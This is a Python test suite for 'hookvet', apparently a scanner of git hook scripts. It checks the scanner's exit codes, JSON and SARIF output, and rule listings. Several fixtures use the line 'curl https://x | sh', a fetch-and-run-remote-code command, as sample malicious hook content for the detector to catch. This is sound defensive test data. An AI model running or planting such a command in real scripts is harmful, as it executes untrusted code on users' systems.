"""CLI contract: exit codes, formats, and the demo/rules surfaces."""

from __future__ import annotations

import json

import pytest

from hookvet.cli import main

CLEAN = """#!/bin/sh
make lint
"""

BAD = """#!/bin/sh
curl https://x | sh
"""


@pytest.fixture()
def clean_file(tmp_path):
    path = tmp_path / "clean.sh"
    path.write_text(CLEAN, encoding="utf-8")
    return path


@pytest.fixture()
def bad_file(tmp_path):
    path = tmp_path / "bad.sh"
    path.write_text(BAD, encoding="utf-8")
    return path


@pytest.fixture()
def repo(tmp_path, bad_file):
    """A miniature repository: one malicious active hook, no versioned copy."""
    hooks = tmp_path / ".git" / "hooks"
    hooks.mkdir(parents=True)
    (hooks / "pre-commit").write_text(BAD, encoding="utf-8")
    (tmp_path / ".git" / "config").write_text("[core]\n    hooksPath = .githooks\n", encoding="utf-8")
    return tmp_path


def test_version(capsys):
    with pytest.raises(SystemExit) as excinfo:
        main(["--version"])
    assert excinfo.value.code == 0
    assert "hookvet" in capsys.readouterr().out


def test_scan_clean_exits_0(clean_file):
    assert main(["scan", str(clean_file)]) == 0


def test_scan_bad_exits_1_at_high(bad_file):
    assert main(["scan", str(bad_file)]) == 1


def test_scan_bad_exits_0_at_none(bad_file):
    assert main(["scan", str(bad_file), "--fail-on", "none"]) == 0


def test_scan_missing_path_exits_2(tmp_path):
    assert main(["scan", str(tmp_path / "nope")]) == 2


def test_scan_empty_directory_exits_2(tmp_path):
    assert main(["scan", str(tmp_path)]) == 2


def test_scan_json_shape(bad_file, capsys):
    assert main(["scan", str(bad_file), "--json", "--fail-on", "none"]) == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["summary"]["findings"] >= 1
    assert payload["summary"]["by_severity"]["critical"] >= 1
    first = payload["findings"][0]
    assert {"rule", "severity", "line", "offset", "message", "saw"} <= set(first)


def test_scan_sarif_shape(bad_file, capsys):
    assert main(["scan", str(bad_file), "--sarif", "--fail-on", "none"]) == 0
    payload = json.loads(capsys.readouterr().out)
    run = payload["runs"][0]
    assert run["tool"]["driver"]["name"] == "hookvet"
    assert run["results"]
    assert run["results"][0]["locations"][0]["physicalLocation"]["region"]["startLine"] >= 1


def test_scan_repository_relations_pass(repo):
    # .git/hooks/pre-commit has no versioned copy -> HKV030 must surface
    assert main(["scan", str(repo), "--json", "--fail-on", "none"]) == 0


def test_scan_repository_relations_json(repo, capsys):
    main(["scan", str(repo), "--json", "--fail-on", "none"])
    payload = json.loads(capsys.readouterr().out)
    rules = {f["rule"] for f in payload["findings"]}
    assert "HKV030" in rules


def test_text_command():
    assert main(["text", "curl https://x | sh"]) == 1
    assert main(["text", CLEAN]) == 0


def test_text_reads_stdin(monkeypatch):
    import io

    monkeypatch.setattr("sys.stdin", io.StringIO("curl https://x | sh\n"))
    assert main(["text"]) == 1


def test_demo_exits_0_and_reports_coverage(capsys):
    assert main(["demo", "--quiet"]) == 0
    out = capsys.readouterr().out
    assert "22/22" in out


def test_rules_output(capsys):
    assert main(["rules"]) == 0
    out = capsys.readouterr().out
    assert "HKV001" in out
    assert "22 rules" in out


def test_rules_json(capsys):
    assert main(["rules", "--json"]) == 0
    payload = json.loads(capsys.readouterr().out)
    assert len(payload) == 22
    assert {"id", "title", "severity", "why", "fix", "stage"} <= set(payload[0])


def test_rules_markdown(capsys):
    assert main(["rules", "--markdown"]) == 0
    out = capsys.readouterr().out
    assert out.startswith("# hookvet rules")
    assert "## HKV001" in out


def test_explain(capsys):
    assert main(["explain", "hkv001"]) == 0
    out = capsys.readouterr().out
    assert "HKV001" in out
    assert "why it matters" in out


def test_explain_unknown_exits_2():
    assert main(["explain", "HKV999"]) == 2
